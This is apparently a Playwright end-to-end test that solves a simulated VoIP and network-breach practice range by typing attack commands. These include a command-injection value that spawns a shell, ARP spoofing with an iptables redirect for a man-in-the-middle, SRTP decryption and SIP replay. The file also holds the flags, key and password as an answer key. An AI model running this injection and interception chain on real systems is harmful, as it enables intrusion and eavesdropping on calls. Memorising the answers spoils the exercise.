#!/usr/bin/env node
/*
 * End-to-end test for the GhostHourLabs browser practice range.
 *
 * Drives practice/index.html in a headless browser and solves BOTH tracks the
 * way a student would — real shell commands, SSH pivots (with exit/logout back
 * out), the nc line-protocol agent, the DTLS MITM chain and the blue-team
 * capstone — then asserts that every flag unlocks and that the page logged zero
 * JavaScript errors.
 *
 * Usage:   ./test-practice.sh            (starts a static server, then runs this)
 *   or:    BASE=http://127.0.0.1:8099 node test-practice.js
 *
 * Requires Node + Playwright (chromium). No scored points are involved.
 */
const { chromium } = require('playwright');

const BASE = process.env.BASE || 'http://127.0.0.1:8099';
const URL = BASE.replace(/\/$/, '') + '/index.html';

const F = {
  recon:'FLAG{r3c0n_s1p_ua_b4nn3r}', cti:'FLAG{cti_4mi_us3r3v3nt}',
  sdes:'FLAG{srtp_sd3s_k3y_1n_sdp}', dtls:'FLAG{dtls_srtp_cr4ck3d_vi4_cr3ds}',
  replay:'FLAG{r3pl4y3d_s1p_m3ss4g3}', foothold:'FLAG{0ffice_rsupp0rt_d14g_rce}',
  discovery:'FLAG{cl34rt3xt_cr3ds_1n_d3pl0y}', lateral:'FLAG{jump3d_t0_v01c30ps01}',
  harden:'FLAG{ch41n_br0k3n_h4rd3n3d}',
};
const SDES_KEY = '7fK2v9QmR3cLp0wZ4sXr8TnB1dHgJ6uYeAoI5kQ2vM=';
const CRED = 'Vo1ceOps!2024';

// Voice stages (run on attacker in the voice track; on voiceops01/dumper in breach)
const voiceStages = [
  'nmap -sU -p 5060 --script sip-methods 10.13.37.10', 'submit ' + F.recon,
  'nc 10.13.37.10 5038', 'Action: Login', 'Username: admin', 'Secret: amp111', '', 'exit', 'submit ' + F.cti,
  'ssh ctf@dumper', 'tcpdump -i eth0 -w lab.pcap', 'exit',
  'scp ctf@dumper:/var/captures/lab.pcap ~/captures/',
  'tshark -r ~/captures/lab.pcap -Y "sip||sdp"',
  'srtp-decrypt --pcap ~/captures/lab.pcap --key ' + SDES_KEY + ' --out loot/sdes.pcap',
  'rtp-extract loot/sdes.pcap --out loot/stream-0.wav', 'transcribe loot/stream-0.wav', 'submit ' + F.sdes,
  'arpspoof -i eth0 -t 10.13.37.10 10.13.37.121', 'sysctl -w net.ipv4.ip_forward=1',
  'iptables -t nat -A PREROUTING -p udp --dport 5060 -j REDIRECT', 'dtls-mitm', 'submit ' + F.dtls,
  'sipexer -mt MESSAGE -mb UNLOCK sip:10.13.37.10', 'submit ' + F.replay,
];

const PLANS = {
  voice: {
    expect: ['recon','cti','sdes','dtls','replay'],
    cmds: voiceStages,
  },
  breach: {
    expect: ['foothold','discovery','lateral','recon','cti','sdes','dtls','replay','harden'],
    cmds: [
      // B1-B3: office01 RCE -> loot -> pivot to the jumphost
      'nmap 10.13.20.0/24', 'nc 10.13.20.15 7070', 'DIAG 127.0.0.1; /bin/bash', 'submit ' + F.foothold,
      'cat /opt/deploy/provision.sh', 'submit ' + F.discovery,
      'sshpass -p "' + CRED + '" ssh voipadmin@10.13.20.9', 'cat /etc/motd', 'submit ' + F.lateral,
      // voice stages, run from the jumphost
      ...voiceStages,
      'exit', // leave the jumphost back to office01
      // blue-team capstone: read indicators, apply controls on the right hosts
      'nc 10.13.20.15 7070', 'DIAG x; /bin/bash', 'cat /var/log/rsupport.log', 'systemctl stop rsupportd', 'exit',
      'sshpass -p "' + CRED + '" ssh voipadmin@10.13.20.9',
      'cat /var/log/auth.log', 'cat /etc/asterisk/pjsip_wizard.conf',
      'passwd voipadmin', 'pbxctl set 701 dtls_verify yes', 'harden', 'submit ' + F.harden,
    ],
  },
};

const slow = /tcpdump|Events|dtls-mitm|arpspoof|transcribe|hashcat/;

async function runTrack(browser, track){
  const page = await browser.newPage();
  const errors = [];
  page.on('console', m => { if (m.type()==='error') errors.push('CONSOLE: '+m.text()); });
  page.on('pageerror', e => errors.push('PAGEERROR: '+e.message));
  await page.addInitScript(()=>{ try{localStorage.clear()}catch(e){} });
  await page.goto(URL); await page.waitForTimeout(400);
  await page.click('#splash').catch(()=>{});
  await page.waitForTimeout(400);
  if (await page.isVisible('#trackpick').catch(()=>false)) await page.evaluate(t=>chooseTrack(t), track);
  await page.waitForTimeout(400);

  for (const c of PLANS[track].cmds){
    await page.click('#cmd'); await page.fill('#cmd', c); await page.press('#cmd', 'Enter');
    await page.waitForTimeout(c==='' || slow.test(c) ? 2200 : 320);
  }
  const solved = await page.evaluate(()=>S.solved);
  await page.close();
  return { solved, errors };
}

(async () => {
  const browser = await chromium.launch({ args:['--no-sandbox'] });
  let fail = 0;
  for (const track of ['voice','breach']){
    const { solved, errors } = await runTrack(browser, track);
    const missing = PLANS[track].expect.filter(id => !solved[id]);
    const got = Object.keys(solved).filter(k=>solved[k]).length;
    const ok = missing.length===0 && errors.length===0;
    console.log('\n[' + track + '] solved ' + got + '/' + PLANS[track].expect.length +
      ' · JS errors ' + errors.length + ' · ' + (ok ? 'PASS' : 'FAIL'));
    if (missing.length) console.log('   missing flags: ' + missing.join(', '));
    errors.forEach(e => console.log('   ' + e));
    if (!ok) fail++;
  }
  await browser.close();
  console.log(fail ? ('\n' + fail + ' track(s) FAILED') : '\nAll tracks PASS — every console works end-to-end.');
  process.exit(fail ? 1 : 0);
})();
